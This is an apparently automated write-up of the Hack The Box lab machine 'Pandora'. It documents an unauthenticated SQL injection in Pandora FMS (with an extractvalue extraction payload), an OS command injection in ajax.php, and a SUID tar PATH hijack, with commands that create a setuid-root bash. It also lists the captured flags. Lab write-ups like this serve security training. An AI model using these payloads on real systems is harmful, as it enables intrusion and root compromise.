# Pandora (HTB machine 423)

- **Difficulty** 46 (Easy), Linux
- **Started** 2026-11-27T13:50:23Z, IP `10.129.138.126`
- **ArTeX task** 138
- **User flag** `3e0b2fc4078b670c54eef00f0e243038` — accepted
- **Root flag** `69c337b0693c9a6eda22d7cbdd09b05a` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 145 blobs referencing `10.129.138.126`.
- ArTeX task `138`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — CVE-2021-32099 Pandora FMS chart_generator.php unauthenticated SQL injection (finding #276, `sqli`)
  - **high** — CVE-2020-13851 Pandora FMS ajax.php events target OS command injection (finding #277, `command_injection`)
  - **high** — SUID /usr/bin/pandora_backup relative-path (tar) hijack to root (finding #278, `privesc_suid_path_hijack`)

## Evidence-backed expansion

### Enumeration

- Host: 10.129.138.126 (HTB "Pandora"), Apache 2.4.41 / PHP, Pandora FMS 7.0NG.742. (finding #276)
- Endpoint: GET /pandora_console/include/chart_generator.php (vhost pandora.panda.htb, docroot /var/www/pandora), parameter session_id. (finding #276)
- Backend: MySQL/MariaDB database pandora, DB layer /var/www/pandora/pandora_console/include/db/mysql.php (error printed at line 114); tables exposed include tusuario, tsessions_php, tevent_response and (via information_schema) the rest of the schema. (finding #276)
- Reference: CVE-2021-32099 (Pandora FMS 7.0NG.742 SQL injection in chart_generator.php). (finding #276)
- Asset: 10.129.138.126 (HTB "Pandora"), HTTP vhost pandora.panda.htb (DocumentRoot /var/www/pandora, localhost-only). (finding #277)
- Application: Pandora FMS 7.0NG.742, console pandora_console. (finding #277)
- Interface: POST /pandora_console/ajax.php, parameters page=include/ajax/events, perform_event_response=1, response_id=<id> (valid tevent_response row, e.g. id 1, type command, command_timeout=90), target=<attacker command>. (finding #277)
- Code: /var/www/pandora/pandora_console/include/ajax/events.php (parameter read at line 63; sink introduced at line 915, system() calls ~lines 978 and 1000). (finding #277)
- Authentication context: any PHP session whose tsessions_php row is accepted by the AJAX endpoint (obtained by login or by session theft). Runs as matt because the vhost uses mpm-itk AssignUserID matt matt. (finding #277)
- Asset: 10.129.138.126 (pandora, asset_id 1919) (finding #278)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #276 (high, `sqli`) — CVE-2021-32099 Pandora FMS chart_generator.php unauthenticated SQL injection**
- **Attack path:** Pandora FMS 7.0NG.742 at 10.129.138.126 interpolates the session_id GET parameter of /pandora_console/include/chart_generator.php directly into a SQL statement (SELECT * FROM tsessions_php WHERE id_session = '<value>' LIMIT 1) without quoting/escaping. A single quote produces a database error printed in the HTTP response, and error-based extraction via extractvalue() lets an attacker read arbitrary rows of the pandora database — user accounts with MD5 hashes and live PHP session IDs — with no console login of their own.
- **Reproduction / commands:** (1) Obtain shell access to the host (in this engagement: ssh daniel@10.129.138.126, password <password omitted>). (2) Confirm the error-based injection (single quote closes the string literal): curl -s "http://127.0.0.1/pandora_console/include/chart_generator.php?session_id=1%27" The response contains: SQL error: You have an error in your SQL syntax ... near ''1'' LIMIT 1' at line 1 … (3) Confirm error-based extraction works (extractvalue echoes the sub-select result into an XPATH error): 1' and extractvalue(1,concat(0x7e,substr((select concat(id_user,0x7c,password) from tusuario limit 1),1,30)))# → XPATH syntax error: '~admin | <hex omitted>' (per … (4) Dump the account table (3 rows) and the session table; reuse the dumped PHPSESSID: → uid=1000(matt) (authenticated as matt with the stolen session).

**Finding #277 (high, `command_injection`) — CVE-2020-13851 Pandora FMS ajax.php events target OS command injection**
- **Attack path:** Pandora FMS 7.0NG.742 on HTB host 10.129.138.126 passes the user-supplied target parameter of POST /pandora_console/ajax.php straight into PHP system() when page=include/ajax/events and perform_event_response is set, so any request carrying a valid Pandora PHP session executes arbitrary OS commands as user matt (uid 1000), the owner of the console vhost under mpm-itk.
- **Reproduction / commands:** (1) Obtain a foothold on the host (here: ssh daniel:<password omitted>@10.129.138.126, uid 1001). The Pandora vhost only answers on 127.0.0.1, so the request is issued from inside the box. (2) Obtain a valid Pandora session. In this run the matt session was pulled from the database via the unauthenticated SQLi in /pandora_console/include/chart_generator.php?session_id= (companion finding #1774): <password omitted> | id_usuario | s:4:"matt";alert_msg | … (3) Confirm a usable tevent_response row of type command exists (here rows 1:90:command, 3:90:url, 5:90:command, 6:90:command). (4) Send the injection request with that session cookie:

**Finding #278 (high, `privesc_suid_path_hijack`) — SUID /usr/bin/pandora_backup relative-path (tar) hijack to root**
- **Attack path:** /usr/bin/pandora_backup on the target is a setuid-root helper (-rwsr-x--- root:matt) that invokes the archiver tar by its bare name, so the calling process's PATH decides which binary runs — and it runs with euid=0. A member of the matt group can point PATH at a directory containing a fake tar, obtaining an arbitrary root command execution and a setuid-root bash, which was used to read /root/root.txt.
- **Reproduction / commands:** (1) Obtain a real shell as matt (uid 1000, gid 1000) on 10.129.138.126. In this engagement that was achieved by writing an SSH public key into /home/matt/.ssh/authorized_keys through the matt-privileged web RCE (finding 277), then logging in over SSH as matt: ssh -i … (2) Confirm the binary and its mode: ls -la /usr/bin/pandora_backup → -rwsr-x--- 1 root matt 16816 Dec 3 2021 /usr/bin/pandora_backup. (3) Plant a fake tar in a writable directory placed first on PATH: printf '#!/bin/bash\ncp /bin/bash /tmp/rb\nchmod 4755 /tmp/rb\n' > /tmp/tar chmod +x /tmp/tar (4) Run the SUID helper with the hijacked PATH: PATH=/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin /usr/bin/pandora_backup Expected: PandoraFMS Backup Utility / Now attempting to backup PandoraFMS client / Backup successful! / Terminating program!, rc=0.

### Privilege escalation

- **Finding #277 (high) — CVE-2020-13851 Pandora FMS ajax.php events target OS command injection:** Pandora FMS 7.0NG.742 on HTB host 10.129.138.126 passes the user-supplied target parameter of POST /pandora_console/ajax.php straight into PHP system() when page=include/ajax/events and perform_event_response is set, so any request carrying a valid Pandora PHP session executes arbitrary OS commands as user matt (uid 1000), the owner of the console vhost under mpm-itk.
- **Finding #278 (high) — SUID /usr/bin/pandora_backup relative-path (tar) hijack to root:** /usr/bin/pandora_backup on the target is a setuid-root helper (-rwsr-x--- root:matt) that invokes the archiver tar by its bare name, so the calling process's PATH decides which binary runs — and it runs with euid=0. A member of the matt group can point PATH at a directory containing a fake tar, obtaining an arbitrary root command execution and a setuid-root bash, which was used to read /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 423).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=138` has status `done`, completed `2026-11-27T14:02:45.96485+00:00`.
- Findings recorded for this task: 3 (finding IDs #276, #277, #278).
- Measured impact recorded in finding reports: #276: Executed live against the target (all numbers below are from executed requests, recorded in the work trace of work#8 / intent 1768): 1 of 1 probe payloads (session_id=1') triggered a DB error: the full query, the DB layer and the file path were returned (... ('SELECT * FROM … | #277: 2 of 2 simple, distinct command payloads (id, cat /home/matt/user.txt) executed and returned their stdout in the HTTP response body, both HTTP 200. The second returned the flag <hex omitted>. 1 of 1 metacharacter-heavy payload (bash -c "id > /tmp/p1 2>&1; ...") produced no …

### Source references

- Queue entry: `notes/queue.json` (id 423, slug `pandora-423`, state `solved`, retired `true`).
- Task record: `data/tasks/138/` (30 files; task name `HTB Pandora (10.129.138.126)`).
- Local ARTEX task DB findings: #276, #277, #278.
- Captured transcripts: `data/transcripts/conv-277.jsonl`, `data/transcripts/conv-278.jsonl`, `data/transcripts/conv-279.jsonl`, `data/transcripts/exp138-planner.jsonl`, `data/transcripts/exp138-worker-i1768.jsonl`, `data/transcripts/exp138-worker-i1777.jsonl`, `data/transcripts/exp138-worker-i1780.jsonl`, `data/transcripts/exp138-worker-i1783.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 145 blobs referencing `10.129.138.126`.
- Historical ARTEX run log: `.work/logs/box-423.log` (main checkout).
